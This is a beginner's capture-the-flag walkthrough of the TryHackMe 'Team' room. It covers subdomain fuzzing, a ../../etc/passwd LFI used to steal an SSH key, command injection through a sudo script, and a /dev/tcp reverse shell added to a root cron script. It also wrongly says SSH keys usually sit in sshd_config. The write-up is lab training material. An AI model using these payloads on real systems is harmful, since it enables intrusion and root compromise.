# TryHackMe - Team | LFI to Root

**Author:** RealMrSniffer  
**Platform:** TryHackMe  
**Difficulty:** Easy  
**Room Link:** https://tryhackme.com/room/teamcw

---

## Introduction
This is an easy but interesting room called "Team" where we have to enumerate 
subdomains, find an LFI (Local File Inclusion) vulnerability, gain access to 
the system and escalate to root.

I will walk you through the way I did it.


> 📝 **Note:** This is my first ever writeup! I hope you all enjoy it and find it helpful. 
> Any feedback is appreciated! 😊

---

## Let's Begin!

As usual, let's start with an Nmap scan.

### Nmap Scan
```bash
nmap -sV 10.49.134.194 -o nmapres
```
**Results:**
- Port 21 - FTP (vsftpd 3.0.5)
- Port 22 - SSH (OpenSSH 8.2p1)
- Port 80 - HTTP (Apache 2.4.41)

<img width="859" height="260" alt="1" src="https://github.com/user-attachments/assets/258749bd-2a12-46b1-b6e7-772de177770f" />

I tried anonymous FTP login but it didn't work, so I moved on to HTTP.

---

## Web Enumeration

The HTTP page was an Apache2 Ubuntu Default Page.

<img width="1549" height="834" alt="3" src="https://github.com/user-attachments/assets/c1b66fea-bc7c-4923-be3b-2533ed5a1bb9" />

I inspected the page source and found a hint to add `team.thm` to `/etc/hosts`:
```bash
echo "MACHINE_IP team.thm" | sudo tee -a /etc/hosts
```

I searched up with this new name and I got this page.

<img width="1551" height="833" alt="5" src="https://github.com/user-attachments/assets/02c965d4-b7dc-43a7-bd02-a6e8cc50bab2" />

I quickly searched for `robots.txt` because I always do that and I will say you should do it too because it may help you.
I found a name called `dale` in robots.txt. Probably some name for the SSH that I found earlier. Or it could even be something for that FTP too.

Anyways I wrote that name down so I don't forget it. It could probably come in handy later.

I did directory scanning using ffuf and found three directories which were images, assets and scripts.
```bash
ffuf -u http://team.thm/FUZZ -c -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-big.txt
```

<img width="829" height="395" alt="7" src="https://github.com/user-attachments/assets/1ac9d51c-306c-42ad-8244-812ab68ee565" />

But nothing was useful because I couldn't access both of them, I could only access images, but that images page is useless because it just has images of the web page.

### Subdomain Enumeration

So I searched for subdomains because I had a little bit of hope there. I searched for subdomains using ffuf.
```bash
ffuf -H "Host: FUZZ.team.thm" -u http://team.thm/ -c -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt -fs 11366
```

**Flags explained:**

| Flag | Description |
|------|-------------|
| `-H` | Set custom Host header |
| `-u` | URL |
| `-c` | Colorize output |
| `-w` | Wordlist file path |
| `-fs` | Filter Size |

I used `-fs` (Filter Size) switch to filter the size `11366` because it was the junk output that I got when I ran that command and I don't need those junk outputs.

And as a result I got a new subdomain called `dev`.

I added that to `/etc/hosts` and looked up that page.

And I got to an interesting page.

<img width="259" height="74" alt="9" src="https://github.com/user-attachments/assets/d32faed5-a95e-40da-be63-7643f8f99cd7" />

---

## LFI (Local File Inclusion)

A placeholder link to team share.
I clicked it.

A page popped up.

<img width="908" height="93" alt="10" src="https://github.com/user-attachments/assets/a1c37670-2d6a-45e1-baca-3240a81ed2bc" />

There is nothing too big on the body of the page. But if you look closer you can see something on the URL.
At once it looked suspicious to me. But then I was sure — it looks like an LFI (Local File Inclusion) vulnerability. The `?page=` parameter directly includes a file from which you can try to read system files.

I tried to do some basic LFI testing.

At first I tried:
```
http://dev.team.thm/script.php?page=../../../../etc/passwd
```

<img width="1381" height="277" alt="11" src="https://github.com/user-attachments/assets/aba938d6-546f-4f49-b4d1-56435768578a" />

And as you can see it returned `/etc/passwd`. So it is vulnerable! ✅

---

## SSH Time

At this point you could try to get anything. I tried to get the `id_rsa` of any user because if you remember there was an SSH port when we did the Nmap scan, so there could be an `id_rsa` inside it.
Usually it belongs in `/etc/ssh/sshd_config`.
I tried to get it and there you go — my instincts were right. I found Dale's `id_rsa`.
Dale was the one who we found earlier on `robots.txt`, you remember?

That's why I told you to always look for `robots.txt` as it may contain some useful stuff.

<img width="1592" height="676" alt="12" src="https://github.com/user-attachments/assets/7e246be9-d584-44d5-a110-3bead3064383" />

I copied the `id_rsa` to my local machine — only the beginning part to the ending part of it. If you don't know how to do it, here's how:

<img width="523" height="570" alt="13" src="https://github.com/user-attachments/assets/c4a1c2af-7afb-4489-8f10-d39182b7c73a" />

Change the permission for it to `600`:
```bash
chmod 600 your_file_name
```

Now let's SSH in!
```bash
ssh -i your_file_name dale@machine_ip
```

There we go! We are in! 🎉

And as you can see we got our first flag just like that.

<img width="414" height="286" alt="14" src="https://github.com/user-attachments/assets/ca9ec4d2-e8d9-4226-a3cc-a791adc128bb" />

---

## Privilege Escalation

Now let's try to escalate our privilege and compromise the machine and get the `root.txt` flag.

First let's try the common privilege escalation methods.

First I tried `sudo -l` thinking that it may have something and I found something.

<img width="1139" height="99" alt="15" src="https://github.com/user-attachments/assets/3002c6c7-1dd1-491f-b14d-b6d4c58beafd" />

`gyles` can run `/home/gyles/admin_checks` with no password.
That means maybe I could do something with that file, let's check it out.

<img width="511" height="307" alt="16" src="https://github.com/user-attachments/assets/d14858dd-85dd-40f5-b122-cd1d7b24aa44" />

If you look closely you will see that there is a command injection vulnerability inside it as I highlighted it for you.

> `read -p "Enter 'date' to timestamp the file: " error` — This line stores any data you type into a variable called `error`.

> `$error 2>/dev/null` — And this line executes it as a command.

So whatever you type gets executed as a command.

So I thought if I can run this script as `gyles`, then I could get a shell as `gyles`.

I ran the command:
```bash
sudo -u gyles /home/gyles/admin_checks
```

When it prompted for the name I typed a random name and when it asked me to enter `date`, instead of entering date I entered `/bin/bash`.

And there you go, as you can see I am dropped into a shell as `gyles`. 🎉

<img width="719" height="154" alt="17" src="https://github.com/user-attachments/assets/98d63e4a-05ea-45f5-9c27-936f308371ec" />

---

## Privilege To Root

Now it's time to get the root flag.

As you can see `gyles` is in the `admin` group. So let's check what the admin group can access.
```bash
find / -group admin 2>/dev/null
```

<img width="300" height="93" alt="18" src="https://github.com/user-attachments/assets/8a68f9f8-24dd-48ac-92a7-2e80b1e936c0" />

As we can see `/usr/local/bin/main_backup.sh` looks interesting.
Let's open it up and see what's inside.

Looks like a backup file to me. So there is probably a crontab assigned for this, so my guess is that if I add a reverse shell into that and listen on my local machine, I could probably get root powers as it has root powers.

So let's add a reverse shell in it.
```bash
#!/bin/bash
bash -c "/bin/bash -i >& /dev/tcp/YOUR_IP/YOUR_PORT 0>&1"

cp -r /var/www/team.thm/* /var/backups/www/team.thm/
```

Now let's listen on our local machine.
```bash
nc -nlvp YOUR_PORT
```

<img width="285" height="65" alt="21" src="https://github.com/user-attachments/assets/69edf3d2-2512-4c01-a18a-a889e47d0c28" />


There we go!
We got our root flag. 🏁

---

## Summary

| Step | Technique |
|------|-----------|
| Recon | Nmap scan, robots.txt |
| Enumeration | ffuf (directories + subdomains) |
| Initial Access | LFI → SSH private key (id_rsa) |
| Privesc 1 | Command injection in sudo script |
| Privesc 2 | Writable cron script running as root |
